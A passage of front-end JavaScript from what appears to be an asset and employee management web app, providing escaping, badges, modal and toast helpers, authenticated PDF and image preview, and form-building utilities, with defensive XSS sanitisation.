/*
 * Small UI toolkit: escaping, badges, modals, toasts, form modals.
 *
 * XSS policy: every dynamic value that enters an HTML template MUST go
 * through esc() (HTML entity encoding). innerHTML is only ever assigned
 * trusted static markup combined with esc()-encoded values — never raw
 * user/API input.
 */
'use strict';

const $ = (sel, root) => (root || document).querySelector(sel);
const $$ = (sel, root) => Array.from((root || document).querySelectorAll(sel));

function esc(v) {
  return String(v == null ? '' : v)
    .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;').replace(/'/g, '&#39;');
}

function docMimeIcon(mime) {
  return mime && mime.includes('pdf') ? 'picture_as_pdf' : 'image';
}

/** Document name cell: clickable when canDownload, blurred lock overlay otherwise. */
function docFileLabel(d, { canDownload, viewAttr = 'data-doc-view' } = {}) {
  const id = esc(d.id);
  const name = esc(d.filename);
  const icon = docMimeIcon(d.mime);
  const lockedTip = esc(t('doc.viewLocked') || 'File on file — viewing locked');
  if (canDownload) {
    return `<div class="doc-cell">
      <span class="ms doc-cell-icon" style="color:var(--on-surface-variant)">${icon}</span>
      <a href="#" class="cell-title doc-link" ${viewAttr}="${id}" title="${esc(t('common.view') || 'View')}">${name}</a>
    </div>`;
  }
  return `<div class="doc-cell">
    <span class="ms doc-cell-icon" style="color:var(--on-surface-variant)">${icon}</span>
    <div class="doc-locked" title="${lockedTip}">
      <span class="doc-locked-filename">${name}</span>
      <span class="doc-locked-badge"><span class="ms ms-sm">lock</span>${lockedTip}</span>
    </div>
  </div>`;
}

/** View/download/delete action buttons for document table rows. */
function docRowActions(d, { canDownload, canDel, viewAttr = 'data-doc-view', dlAttr = 'data-doc-dl', delAttr = 'data-doc-del' } = {}) {
  const id = esc(d.id);
  const lockedTip = esc(t('doc.viewLocked') || 'File on file — viewing locked');
  if (!canDownload && !canDel) return '';
  return `${canDownload ? `
    <button type="button" class="btn btn-outline btn-sm" ${viewAttr}="${id}" title="${esc(t('common.view') || 'View')}"><span class="ms">visibility</span></button>
    <button type="button" class="btn btn-outline btn-sm" ${dlAttr}="${id}" title="${esc(t('common.download') || 'Download')}"><span class="ms">download</span></button>` : `
    <span class="btn btn-outline btn-sm doc-btn-locked" title="${lockedTip}"><span class="ms">lock</span></span>`}
    ${canDel ? `<button type="button" class="btn btn-outline btn-sm" ${delAttr}="${id}"><span class="ms">delete</span></button>` : ''}`;
}

/** Inline blurred chips for compact document lists (e.g. asset history). */
function docInlineLinks(docs, { canDownload, viewAttr = 'data-mdoc-dl' } = {}) {
  const lockedTip = esc(t('doc.viewLocked') || 'File on file — viewing locked');
  return (docs || []).map((d) => {
    if (canDownload) {
      return `<a href="#" ${viewAttr}="${esc(d.id)}" class="doc-link">${esc(d.filename)}</a>`;
    }
    return `<span class="doc-locked doc-locked-inline" title="${lockedTip}">
      <span class="doc-locked-filename">${esc(d.filename)}</span>
      <span class="doc-locked-badge"><span class="ms ms-sm">lock</span></span>
    </span>`;
  }).join(' · ');
}

/** Strip dangerous markup from contenteditable print previews before innerHTML assignment. */
function sanitizePrintHtml(html) {
  const template = document.createElement('template');
  template.innerHTML = String(html || '');
  template.content.querySelectorAll(
    'script, iframe, object, embed, link, meta, base, form, svg, math'
  ).forEach((el) => el.remove());
  const walk = (root) => {
    [...root.querySelectorAll('*')].forEach((el) => {
      [...el.attributes].forEach((attr) => {
        const name = attr.name.toLowerCase();
        const val = String(attr.value || '').trim().toLowerCase();
        const drop =
          name.startsWith('on')
          || name === 'srcdoc'
          || name === 'xlink:href'
          || name === 'formaction'
          || ((name === 'href' || name === 'src' || name === 'action' || name === 'poster')
            && (val.startsWith('javascript:') || val.startsWith('data:text/html') || val.startsWith('vbscript:')));
        if (drop) el.removeAttribute(attr.name);
      });
      walk(el);
    });
  };
  walk(template.content);
  return template.innerHTML;
}

/** Safe http(s) href for anchors; returns null if scheme is not allowed. */
function safeHref(url) {
  const s = String(url == null ? '' : url).trim();
  if (!s) return null;
  try {
    const u = new URL(s, window.location.origin);
    if (u.protocol !== 'http:' && u.protocol !== 'https:') return null;
    return u.href;
  } catch {
    return null;
  }
}

/** Navigation generation — views skip stale rerenders after route changes. */
let currentNavGen = 0;
function bumpNavGen() { return ++currentNavGen; }
function isStaleView(el) {
  return el && el.dataset.navGen && Number(el.dataset.navGen) !== currentNavGen;
}

const STATUS_PILLS = {
  'In Stock': 'pill-emerald',
  'Assigned': 'pill-indigo',
  'In Repair': 'pill-amber',
  'Scrap': 'pill-slate',
  'Sold': 'pill-blue',
  'Reserved': 'pill-amber',
  'Active': 'pill-emerald',
  'Inactive': 'pill-slate',
  'Owner': 'pill-rose',
  'Admin': 'pill-indigo',
  'Helpdesk': 'pill-emerald',
  'Viewer': 'pill-slate',
  'assigned': 'pill-indigo',
  'returned': 'pill-emerald',
  'sent_to_repair': 'pill-amber',
  'repair_update': 'pill-amber',
  'created': 'pill-blue',
  'updated': 'pill-slate',
  'placed': 'pill-indigo',
  'responsible_changed': 'pill-indigo',
  'status_changed': 'pill-amber',
  'line_assigned': 'pill-blue',
  'line_unassigned': 'pill-rose',
  'Completed': 'pill-emerald',
};
// Canonical asset/employee status values map to translation keys for DISPLAY
// only — the underlying value stays English so filters, API calls and
// comparisons elsewhere keep working unchanged.
const STATUS_I18N = {
  'In Stock': 'status.inStock',
  'Assigned': 'status.assigned',
  'In Repair': 'status.inRepair',
  'Reserved': 'status.reserved',
  'Scrap': 'status.scrap',
  'Sold': 'status.sold',
  'Active': 'status.active',
  'Inactive': 'status.inactive',
};
function statusLabel(text) {
  const key = STATUS_I18N[text];
  if (!key || typeof t !== 'function') return text;
  const out = t(key);
  return out && out !== key ? out : text;
}
/** t(key) with its {name} slots filled in. */
function tx(key, vars = {}) {
  return t(key).replace(/\{(\w+)\}/g, (slot, name) => (name in vars ? String(vars[name] ?? '') : slot));
}
/** Handover design in the reader's language; saved templates keep the name people gave them. */
function designName(design) {
  const key = 'dsg.' + String(design?.id || '').replace(/^a4-/, '');
  const name = t(key);
  return name === key ? (design?.name || design?.id || '') : name;
}
function badge(text) {
  return `<span class="pill ${STATUS_PILLS[text] || 'pill-slate'}">${esc(statusLabel(text))}</span>`;
}

/** "Elif Yılmaz" → "EY" for avatar circles. */
function initials(name) {
  return String(name || '?').trim().split(/\s+/).map((w) => w[0]).slice(0, 2).join('').toUpperCase();
}

/** Material Symbols icon inside a colored chip square. */
function iconChip(icon, tone) {
  return `<span class="icon-chip chip-${tone}"><span class="ms">${icon}</span></span>`;
}

/**
 * Attach a delegated click handler to a view container, aborting the previous
 * one first. Views re-render into the same #view element, so without this,
 * listeners would accumulate across renders and navigations (double modals,
 * repeated print dialogs).
 */
function bindView(el, handler) {
  if (el._viewAbort) el._viewAbort.abort();
  el._viewAbort = new AbortController();
  el.addEventListener('click', handler, { signal: el._viewAbort.signal });
}

function fmtDate(v) {
  if (!v) return '—';
  const d = typeof v === 'object' && v._seconds ? new Date(v._seconds * 1000) : new Date(v);
  return isNaN(d) ? '—' : d.toLocaleDateString(i18nLang(), typeof v === 'string' && /^\d{4}-\d{2}-\d{2}$/.test(v) ? {timeZone:'UTC'} : undefined);
}
/** Today as YYYY-MM-DD where the reader is; toISOString() would give the UTC day. */
function localDay(d = new Date()) {
  return [d.getFullYear(), d.getMonth() + 1, d.getDate()].map((n) => String(n).padStart(2, '0')).join('-');
}
function fmtDateTime(v) {
  if (!v) return '—';
  const d = typeof v === 'object' && v._seconds ? new Date(v._seconds * 1000) : new Date(v);
  return isNaN(d) ? '—' : d.toLocaleString(i18nLang());
}

/* ---- toasts ---- */
function approvalSummary(a) {
  return a.type === 'hr_request' ? String(a.summary || '').replace(/^Offboarding/, t('hr.reviewOffboard')) : a.summary;
}

function exitReview(a) {
  if (!a.exit) return '';
  return `<div class="form-field full"><label>${esc(t('hr.notes'))}</label><div class="tk-desc">${esc(a.exit.notes || '—')}</div>
    <label>${esc(t('myz.assets'))} (${a.exit.assets.length})</label><div class="tk-desc">${esc(a.exit.assets.join(', ') || '—')}</div></div>`;
}

function toast(message, type = 'info') {
  if (message === t('mtk.apNotPending') && Array.from(document.querySelectorAll('#toast-root .toast')).some(el => el.textContent === message)) return;
  const el = document.createElement('div');
  el.className = 'toast' + (type === 'error' ? ' toast-error' : type === 'success' ? ' toast-success' : type === 'warning' ? ' toast-warning' : '');
  el.textContent = message; // textContent: no markup interpretation
  $('#toast-root').appendChild(el);
  setTimeout(() => el.remove(), 4200);
}

/* ---- approval decisions ---- */
/** Where approvals are switched on, named with the labels those screens carry. */
function approvalsOffText() {
  const place = (...keys) => keys.map((k) => t(k)).join(' › ');
  const path = place('nav.tickets', 'common.settings', 'rt.title', 'rt.enableApprovals');
  if (AppConfig.ticketingEnabled) return tx('po.enable', { path });
  // The Service Desk menu is hidden while its module is off, so the module comes first.
  return tx('po.enableModule', { module: place('nav.integrations', 'int.ticketing.title', 'int.ticketing.toggle'), path });
}
// Someone else decided, withdrew or moved the request on while it was on screen.
const APPROVAL_MOVED = /^(This request has changed in the meantime|This request has already been decided|Already decided|Request closed|Only (a )?pending requests? can be )/;
/** Is what the screen shows out of date? Any 409 counts, whatever its reason. */
function approvalMoved(err) {
  return err.status === 409 || APPROVAL_MOVED.test(err.message);
}
function approvalErrorText(err) {
  return APPROVAL_MOVED.test(err.message) ? t('ap.moved') : err.message;
}

/* ---- modals ---- */
// Keep Tab inside the topmost dialog without taking focus from its own widgets.
function containDialogTab(e, dialog) {
  if (e.key !== 'Tab' || e.defaultPrevented) return;
  const stops = $$('button, input, textarea, select, a[href], [tabindex], [contenteditable="true"]', dialog)
    .filter((el) => el.tabIndex >= 0 && !el.matches(':disabled') && !el.closest('[inert]')
      && el.getClientRects().length && getComputedStyle(el).visibility !== 'hidden');
  const edge = e.shiftKey ? stops[0] : stops.at(-1);
  if (!edge || document.activeElement === edge || !dialog.contains(document.activeElement)
      || (e.shiftKey && document.activeElement === dialog)) {
    e.preventDefault();
    ((e.shiftKey ? stops.at(-1) : stops[0]) || dialog).focus();
  }
}

function openModal({ title, body, foot, drawer = false, wide, xwide, onMount, onClose, dismissible = true, stack = false, icon }) {
  if (!stack) closeModal(true);
  const overlay = document.createElement('div');
  overlay._returnFocus = document.activeElement;
  overlay.className = 'modal-overlay' + (drawer ? ' ws-drawer' : '') + (stack ? ' modal-stacked' : '');
  if (!dismissible) overlay.classList.add('modal-locked');
  const sizeClass = xwide ? ' modal-xl' : (wide ? ' modal-lg' : '');
  // body/foot are templates built by callers; all dynamic values inside them
  // are esc()-encoded at the call site.
  overlay.innerHTML = `
    <div class="modal${sizeClass}" role="dialog" aria-modal="true" tabindex="-1" aria-label="${esc(title)}">
      <div class="modal-head">
        <h3>${icon ? `<span class="ms">${esc(icon)}</span> ` : ''}${esc(title)}</h3>
        ${dismissible ? `<button type="button" class="modal-close" data-close aria-label="${esc(t('common.close'))}">×</button>` : ''}
      </div>
      <div class="modal-body">${body == null ? '' : body}</div>
      ${foot ? `<div class="modal-foot">${foot}</div>` : ''}
    </div>`;
  // Backdrop dismiss: pointerdown AND click both on the overlay (not the sheet).
  // Bubble phase — avoids capture-phase pointerup races that dismiss a freshly
  // opened sheet or leave a dimmed lockout. Still ignores focus-scroll landings
  // where only the final click hits the dimmed area (parent-picker safe).
  const openedAt = Date.now();
  let backdropPointerDown = false;
  overlay.addEventListener('pointerdown', (e) => {
    backdropPointerDown = dismissible && e.target === overlay;
  });
  overlay.addEventListener('pointercancel', () => { backdropPointerDown = false; });
  overlay.addEventListener('click', (e) => {
    if (!dismissible) return;
    if (e.target.closest('[data-close]')) {
      closeModal();
      return;
    }
    if (Date.now() - openedAt < 275) {
      backdropPointerDown = false;
      return;
    }
    if (e.target === overlay && backdropPointerDown) closeModal();
    backdropPointerDown = false;
  });
  const dialog = overlay.querySelector('[role="dialog"]');
  const onKey = (e) => {
    if (e.defaultPrevented || $('#modal-root')?.lastElementChild !== overlay) return;
    if (e.key === 'Tab') return containDialogTab(e, dialog);
    if (e.key !== 'Escape' || !dismissible) return;
    e.preventDefault();
    closeModal();
  };
  document.addEventListener('keydown', onKey);
  const userOnClose = typeof onClose === 'function' ? onClose : null;
  overlay._onCloseCleanup = () => {
    document.removeEventListener('keydown', onKey);
    if (userOnClose) {
      try { userOnClose(); } catch { /* ignore */ }
    }
  };
  document.body.classList.add('modal-open');
  const root = $('#modal-root');
  if (!root) return overlay;
  root.appendChild(overlay);
  dialog.focus({ preventScroll: true });
  if (onMount) {
    try { onMount(overlay); } catch (err) {
      console.error(err);
      try { toast(err.message || 'Modal failed to initialize', 'error'); } catch { /* ignore */ }
    }
  }
  return overlay;
}
/** Close the topmost modal. Pass `all=true` to clear the whole stack (default openModal). */
/**
 * Close the top window, every window (`all`), or one given window (`only`).
 * Work that may itself open a window must name its own: by the time it ends,
 * the top one can be the result it just opened.
 */
function closeModal(all = false, only = null) {
  const root = $('#modal-root');
  if (!root) return;
  const closeOne = (open) => {
    if (!open) return;
    if (typeof open._onCloseCleanup === 'function') {
      const fn = open._onCloseCleanup;
      open._onCloseCleanup = null;
      try { fn(); } catch { /* ignore */ }
    }
    const previous = open._returnFocus;
    open.remove();
    if (previous?.isConnected && document.activeElement === document.body) {
      previous.focus({ preventScroll: true });
    }
  };
  if (only) {
    if (only.isConnected) closeOne(only);
  } else if (all) {
    while (root.firstElementChild) closeOne(root.lastElementChild);
  } else {
    closeOne(root.lastElementChild);
  }
  if (!root.firstElementChild) document.body.classList.remove('modal-open');
}

/** Download a Bearer-protected file (plain <a> cannot send Authorization). */
async function downloadAuthed(url) {
  try {
    const resp = await fetch(url, { headers: { Authorization: 'Bearer ' + Auth.token } });
    if (!resp.ok) throw new Error(await refusalText(resp));
    const blob = await resp.blob();
    const objUrl = URL.createObjectURL(blob);
    const dl = document.createElement('a');
    dl.href = objUrl;
    dl.download = (resp.headers.get('Content-Disposition') || '').match(/filename="(.+?)"/)?.[1] || 'document';
    document.body.appendChild(dl);
    dl.click();
    dl.remove();
    setTimeout(() => URL.revokeObjectURL(objUrl), 5000);
  } catch (err) { toast(err.message, 'error'); }
}

/**
 * PDF.js (Mozilla, Apache-2.0) vendored under js/vendor — loaded on first
 * preview only. Handing a blob to <embed> depends on a browser PDF plugin that
 * phones don't have (and some desktop builds don't either), so we rasterise the
 * pages ourselves and the preview stays in the same tab everywhere.
 */
function loadPdfJs() {
  if (window.pdfjsLib) return Promise.resolve(window.pdfjsLib);
  if (loadPdfJs._p) return loadPdfJs._p;
  loadPdfJs._p = new Promise((resolve, reject) => {
    const s = document.createElement('script');
    s.src = '/js/vendor/pdf.min.js';
    s.async = true;
    s.onload = () => {
      if (!window.pdfjsLib) { reject(new Error('PDF viewer failed to load')); return; }
      window.pdfjsLib.GlobalWorkerOptions.workerSrc = '/js/vendor/pdf.worker.min.js';
      resolve(window.pdfjsLib);
    };
    s.onerror = () => reject(new Error('PDF viewer failed to load'));
    document.head.appendChild(s);
  });
  return loadPdfJs._p;
}

const PDF_PREVIEW_MAX_PAGES = 20;

/** Draw every page of `data` (ArrayBuffer) into `host` as width-fitted canvases. */
async function renderPdfPreview(host, data, onFail) {
  try {
    const pdfjsLib = await loadPdfJs();
    // Every PDF rendered here is user-supplied — an uploaded scan, or a form
    // pulled in by the bulk zimmet import. `isEvalSupported: false` stops pdf.js
    // compiling font programs out of that file (the CVE-2024-4367 class, which
    // turns a crafted font into script running in this origin). The app's CSP
    // has no 'unsafe-eval' and already blocks it, but this must not depend on
    // one CSP directive nobody remembers is load-bearing.
    const pdf = await pdfjsLib.getDocument({ data, isEvalSupported: false }).promise;
    const cssWidth = host.clientWidth || 600;
    // Cap the backing store so a phone doesn't blow its memory budget on a
    // retina-sized canvas per page.
    const dpr = Math.min(window.devicePixelRatio || 1, 2);
    host.innerHTML = '';
    const pageCount = Math.min(pdf.numPages, PDF_PREVIEW_MAX_PAGES);
    if (pageCount < 1) {
      // Structurally valid but empty (demo placeholders, truncated uploads) —
      // say so instead of leaving a blank box.
      host.innerHTML = `<div class="table-empty" style="padding:28px">${esc(t('doc.emptyPdf'))}</div>`;
      return;
    }
    for (let n = 1; n <= pageCount; n += 1) {
      const page = await pdf.getPage(n);
      const unit = page.getViewport({ scale: 1 });
      const viewport = page.getViewport({ scale: (cssWidth / unit.width) * dpr });
      const canvas = document.createElement('canvas');
      canvas.className = 'doc-pdf-page';
      canvas.width = Math.round(viewport.width);
      canvas.height = Math.round(viewport.height);
      host.appendChild(canvas);
      await page.render({ canvasContext: canvas.getContext('2d'), viewport }).promise;
    }
    if (pdf.numPages > pageCount) {
      const more = document.createElement('div');
      more.className = 'cell-sub doc-pdf-more';
      more.textContent = `+${pdf.numPages - pageCount}`;
      host.appendChild(more);
    }
  } catch {
    onFail();
  }
}

/**
 * Open a protected document in a stacked lightbox popup (does NOT close the
 * underlying employee/repair modal). PDFs and images render from a blob URL.
 */
async function viewAuthed(url, title) {
  try {
    const sep = url.includes('?') ? '&' : '?';
    const resp = await fetch(url + sep + 'view=1', { headers: { Authorization: 'Bearer ' + Auth.token } });
    if (!resp.ok) throw new Error(await refusalText(resp));
    const blob = await resp.blob();
    const headerMime = (resp.headers.get('Content-Type') || '').split(';')[0].trim().toLowerCase();
    const cd = resp.headers.get('Content-Disposition') || '';
    const star = cd.match(/filename\*=UTF-8''([^;]+)/i);
    const plain = cd.match(/filename="([^"]+)"/i) || cd.match(/filename=([^;]+)/i);
    let filename = title || 'Document';
    if (star) {
      try { filename = decodeURIComponent(star[1].trim()); } catch { /* keep */ }
    } else if (plain) {
      filename = plain[1].trim();
    }
    const looksPdf = headerMime === 'application/pdf' || /\.pdf$/i.test(filename)
      || (blob.type || '').toLowerCase() === 'application/pdf';
    const looksImg = /^image\//.test(headerMime) || /^image\//.test(blob.type || '')
      || /\.(png|jpe?g|webp|gif)$/i.test(filename);
    const mime = looksPdf ? 'application/pdf'
      : (looksImg ? (headerMime.startsWith('image/') ? headerMime : (blob.type || 'image/jpeg'))
        : ((blob.type || headerMime || '').split(';')[0].trim().toLowerCase()));
    const typed = new Blob([blob], { type: mime || 'application/octet-stream' });
    const objUrl = URL.createObjectURL(typed);
    const isImg = /^image\//.test(mime);
    const isPdf = mime === 'application/pdf';

    let media;
    if (isImg) {
      media = `<img class="doc-viewer-img" src="${objUrl}" alt="${esc(filename)}">`;
    } else if (isPdf) {
      // Pages are drawn into this host by renderPdfPreview() once the modal is in
      // the DOM (it needs the measured width).
      media = `<div class="doc-pdf" id="doc-pdf-host"><div class="table-empty">${esc(t('common.loading'))}</div></div>`;
    } else {
      media = `<div class="table-empty" style="padding:28px">${esc(t('doc.previewUnavailable'))}</div>`;
    }

    const overlay = document.createElement('div');
    overlay.className = 'modal-overlay doc-lightbox';
    overlay.innerHTML = `
      <div class="modal modal-xl doc-lightbox-panel">
        <div class="modal-head">
          <h3>${esc(filename)}</h3>
          <button type="button" class="modal-close" data-doc-close aria-label="${esc(t('common.close'))}">×</button>
        </div>
        <div class="modal-body doc-lightbox-body">${media}</div>
        <div class="modal-foot">
          <button type="button" class="btn btn-outline" data-doc-close>${esc(t('common.close'))}</button>
          <a class="btn btn-primary" href="${objUrl}" download="${esc(filename)}">
            <span class="ms">download</span> ${esc(t('common.download'))}</a>
        </div>
      </div>`;
    let handedOff = false; // a tab now owns the blob — revoking would blank it
    const close = () => {
      if (!handedOff) { try { URL.revokeObjectURL(objUrl); } catch { /* ignore */ } }
      overlay.remove();
      if (!$('#modal-root')?.firstElementChild && !$('.doc-lightbox')) {
        document.body.classList.remove('modal-open');
      }
    };
    overlay.addEventListener('click', (e) => {
      if (e.target.closest('[data-doc-open]')) {
        handedOff = true;
        if (!window.open(objUrl, '_blank')) {
          // Popup blocked (common in in-app browsers) — hand the blob to this tab
          // instead. The native viewer takes over and Back returns to the app.
          toast(t('doc.popupBlocked'), 'error');
          try { window.location.assign(objUrl); } catch { /* download button remains */ }
        }
        return;
      }
      if (e.target === overlay || e.target.closest('[data-doc-close]')) close();
    });
    document.body.classList.add('modal-open');
    document.body.appendChild(overlay);

    if (isPdf) {
      const host = $('#doc-pdf-host', overlay);
      // Last resort only: if PDF.js itself can't load, offer the OS viewer.
      const onFail = () => {
        host.innerHTML = `
          <div class="doc-viewer-fallback">
            <span class="ms">picture_as_pdf</span>
            <p class="cell-sub">${esc(t('doc.previewUnavailable'))}</p>
            <button type="button" class="btn btn-primary btn-lg" data-doc-open>
              <span class="ms">open_in_new</span> ${esc(t('doc.openInTab'))}</button>
          </div>`;
      };
      renderPdfPreview(host, await typed.arrayBuffer(), onFail);
    }
  } catch (err) { toast(err.message, 'error'); }
}

/*
 * Declarative form modal.
 * fields: [{ name, label, type: text|number|email|password|date|select|textarea|checkbox|employeeSearch,
 *            options: [{value,label}], required, value, placeholder, full,
 *            selected: { id, fullName } // for employeeSearch }]
 */
function formModal({ title, fields, submitLabel, wide, onSubmit, onMount: extraMount, stack = false, onClose }) {
  const saveLbl = t(submitLabel || 'Save');
  const inputs = fields.map((f) => {
    if (f.type === 'html') {
      return `<div class="form-field ${f.full ? 'full' : ''}" ${f.id ? `id="${esc(f.id)}"` : ''}>${
        f.label ? `<label>${esc(t(f.label))}</label>` : ''
      }${f.html || ''}</div>`;
    }
    if (f.type === 'checkbox') {
      // The whole row is the label so the text itself toggles the box.
      return `<div class="form-field ${f.full ? 'full' : ''}">
        <label class="check-row"><input type="checkbox" name="${esc(f.name)}" ${f.value ? 'checked' : ''}>
        <span>${esc(t(f.label))}</span></label>${
        f.hint ? `<div class="check-hint">${esc(t(f.hint))}</div>` : ''}</div>`;
    }
    const val = f.value != null ? esc(f.value) : '';
    let control;
    if (f.type === 'employeeSearch') {
      control = `<div class="emp-search-host" data-emp-search="${esc(f.name)}"></div>`;
    } else if (f.type === 'selectOther') {
      const OTHER = '__other__';
      const opts = f.options || [];
      const isOtherish = (v) => v === OTHER || /^other$/i.test(String(v || ''));
      const known = opts.some((o) => String(typeof o === 'object' ? o.value : o) === String(f.value ?? ''));
      const useOther = !!(f.value && !known) || isOtherish(f.value);
      const selectOtherOpt = !!(f.value && !known);
      control = `<select name="${esc(f.name)}" data-select-other="${esc(f.name)}" ${f.required ? 'required' : ''}>
        ${opts.map((o) => {
          const v = typeof o === 'object' ? o.value : o;
          const l = typeof o === 'object' ? o.label : o;
          return `<option value="${esc(v)}" ${!selectOtherOpt && String(v) === String(f.value) ? 'selected' : ''}>${esc(l)}</option>`;
        }).join('')}
        <option value="${OTHER}" ${selectOtherOpt ? 'selected' : ''}>${esc(f.otherLabel || 'Other (type manually)…')}</option>
      </select>
      <input type="text" name="${esc(f.name)}__other" maxlength="${f.maxLength || 60}"
        class="${useOther ? '' : 'hidden'}" data-other-for="${esc(f.name)}"
        placeholder="${esc(f.otherPlaceholder || 'Type custom value…')}"
        value="${selectOtherOpt ? esc(f.value) : ''}" style="margin-top:8px">`;
    } else if (f.type === 'select') {
      control = `<select name="${esc(f.name)}" ${f.required ? 'required' : ''}>
        ${(f.options || []).map((o) => {
          const v = typeof o === 'object' ? o.value : o;
          const l = typeof o === 'object' ? o.label : o;
          return `<option value="${esc(v)}" ${String(v) === String(f.value) ? 'selected' : ''}>${esc(l)}</option>`;
        }).join('')}
      </select>`;
    } else if (f.type === 'textarea') {
      control = `<textarea name="${esc(f.name)}" placeholder="${esc(f.placeholder || '')}">${val}</textarea>`;
    } else {
      control = `<input type="${f.type || 'text'}" name="${esc(f.name)}" value="${val}"
        placeholder="${esc(f.placeholder || '')}" ${f.required ? 'required' : ''} ${f.step ? `step="${f.step}"` : ''}
        ${f.min != null ? `min="${esc(f.min)}"` : ''} ${f.nonBlank ? 'pattern=".*\\S.*"' : ''}>`;
    }
    return `<div class="form-field ${f.full ? 'full' : ''}"><label>${esc(t(f.label))}</label>${control}</div>`;
  }).join('');

  openModal({
    title: t(title),
    wide,
    stack,
    onClose,
    body: `<form id="modal-form"><div class="form-grid">${inputs}</div><div id="modal-form-error"></div></form>`,
    foot: `<button class="btn btn-outline" data-close>${esc(t('common.cancel'))}</button>
           <button class="btn btn-primary" type="submit" form="modal-form">${esc(saveLbl)}</button>`,
    onMount(overlay) {
      const form = $('#modal-form', overlay);
      const pickers = {};
      fields.forEach((f) => {
        if (f.type !== 'employeeSearch') return;
        const host = overlay.querySelector(`[data-emp-search="${f.name}"]`);
        if (!host) return;
        pickers[f.name] = mountEmployeeSearchField(host, {
          name: f.name,
          selected: f.selected || (f.value ? { id: f.value, fullName: f.selectedLabel || '' } : null),
          required: !!f.required,
          placeholder: f.placeholder,
          searchUrl: f.searchUrl,
          excludeIds: f.excludeIds,
          filterEmployee: f.filterEmployee,
          onChange: f.onChange,
        });
      });
      overlay.querySelectorAll('select[data-select-other]').forEach((sel) => {
        const other = overlay.querySelector(`input[data-other-for="${sel.dataset.selectOther}"]`);
        if (!other) return;
        const sync = () => {
          const show = sel.value === '__other__' || /^other$/i.test(sel.value);
          other.classList.toggle('hidden', !show);
          if (show) other.focus();
        };
        sel.addEventListener('change', sync);
        sync();
      });
      if (typeof extraMount === 'function') extraMount(overlay, form);
      form.addEventListener('submit', async (e) => {
        e.preventDefault();
        const data = {};
        for (const f of fields) {
          if (f.type === 'html') continue;
          if (f.type === 'employeeSearch') {
            const picker = pickers[f.name];
            if (picker && f.required && !picker.validate()) {
              toast(t('network.ownerRequired') || 'Responsible person is required', 'error');
              return;
            }
            const id = picker ? picker.getId() : '';
            data[f.name] = id || undefined;
            continue;
          }
          if (f.type === 'selectOther') {
            let v = form.elements.namedItem(f.name).value;
            const custom = String(form.elements[`${f.name}__other`]?.value || '').trim();
            if (v === '__other__') {
              if (!custom) {
                toast(f.otherRequiredMsg || 'Please type a custom value', 'error');
                return;
              }
              v = custom;
            } else if (/^other$/i.test(v) && custom) {
              v = custom;
            }
            data[f.name] = v || undefined;
            continue;
          }
          if (f.type === 'checkbox') {
            data[f.name] = !!form.elements.namedItem(f.name).checked;
            continue;
          }
          let v = form.elements.namedItem(f.name).value;
          if (f.type === 'number') v = v === '' ? undefined : Number(v);
          if (v === '') v = undefined;
          data[f.name] = v;
        }
        const btn = overlay.querySelector('.modal-foot .btn-primary');
        btn.disabled = true;
        try {
          // false: called off in a window of its own; the form stays as it was.
          if (await onSubmit(data) === false) { btn.disabled = false; return; }
          closeModal(false, overlay);
        } catch (err) {
          btn.disabled = false;
          toast(err.message + (Array.isArray(err.details)
            ? ' — ' + err.details.map((d) => d.reason || JSON.stringify(d)).join('; ')
            : ''), 'error');
          const box = $('#modal-form-error', overlay);
          if (box) box.innerHTML = '';
        }
      });
      const first = form.querySelector('input:not([type="hidden"]),select,textarea');
      if (first) first.focus();
    },
  });
}

/**
 * Inline employee typeahead (server-side search). Works inside modals.
 * Returns { getId, getSelected, setSelected, clear }.
 */
function mountEmployeeSearchField(container, {
  name = 'employeeId',
  selected = null,
  required = false,
  placeholder,
  excludeIds = [],
  filterEmployee,
  onChange,
  // Override the source of candidates. Anything returning
  // [{ id, fullName, email, department }] works — e.g. the IT-user form points
  // this at employees who do NOT already hold a login.
  searchUrl = null,
} = {}) {
  const ph = placeholder || t('common.searchEmployee') || 'Search by name, email or department…';
  const excluded = new Set((excludeIds || []).filter(Boolean));
  let current = selected && selected.id
    ? { id: selected.id, fullName: selected.fullName || selected.id }
    : null;
  let timer = null;
  let seq = 0;

  // Do NOT put HTML `required` on the hidden input — browsers block submit
  // silently when a hidden required field is empty (no visible validation UI).
  container.innerHTML = `
    <input type="hidden" name="${esc(name)}" value="${esc(current ? current.id : '')}" data-emp-required="${required ? '1' : '0'}">
    <div class="emp-search-picked ${current ? '' : 'hidden'}" data-picked>
      <span class="avatar" data-av>${current ? esc(initials(current.fullName)) : ''}</span>
      <div class="grow">
        <strong data-name>${current ? esc(current.fullName) : ''}</strong>
        <span class="cell-sub" data-meta></span>
      </div>
      <button type="button" class="btn btn-outline btn-sm" data-clear title="${esc(t('common.clear'))}" aria-label="${esc(t('common.clear'))}">
        <span class="ms">close</span>
      </button>
    </div>
    <div class="emp-search-find ${current ? 'hidden' : ''}" data-find>
      <div class="search-box"><span class="ms">search</span>
        <input type="text" data-q placeholder="${esc(ph)}" autocomplete="off" spellcheck="false"></div>
      <div class="emp-search-results" data-results>
        <div class="cell-sub">${esc(t('common.typeToSearch') || 'Type a name to filter…')}</div>
      </div>
    </div>
    <div class="emp-search-error hidden" data-err></div>`;

  const hidden = container.querySelector(`input[name="${name}"]`);
  const picked = $('[data-picked]', container);
  const find = $('[data-find]', container);
  const q = $('[data-q]', container);
  const results = $('[data-results]', container);
  const errEl = $('[data-err]', container);

  function setError(msg) {
    if (!msg) {
      errEl.classList.add('hidden');
      errEl.textContent = '';
      container.classList.remove('emp-search-invalid');
      return;
    }
    errEl.textContent = msg;
    errEl.classList.remove('hidden');
    container.classList.add('emp-search-invalid');
  }

  function showPicked(emp) {
    current = emp;
    hidden.value = emp ? emp.id : '';
    setError('');
    if (emp) {
      $('[data-av]', picked).textContent = initials(emp.fullName);
      $('[data-name]', picked).textContent = emp.fullName;
      $('[data-meta]', picked).textContent = [emp.department, emp.email].filter(Boolean).join(' · ');
      picked.classList.remove('hidden');
      find.classList.add('hidden');
      q.value = '';
      results.innerHTML = `<div class="cell-sub">${esc(t('common.typeToSearch') || 'Type a name to filter…')}</div>`;
    } else {
      picked.classList.add('hidden');
      find.classList.remove('hidden');
      setTimeout(() => q.focus(), 30);
    }
    if (typeof onChange === 'function') onChange(emp);
  }

  function renderList(emps) {
    const list = (emps || []).filter((p) => !excluded.has(p.id) && (!filterEmployee || filterEmployee(p)));
    if (!list.length) {
      results.innerHTML = `<div class="cell-sub">${esc(t('common.noMatches') || 'No matching employees.')}</div>`;
      return;
    }
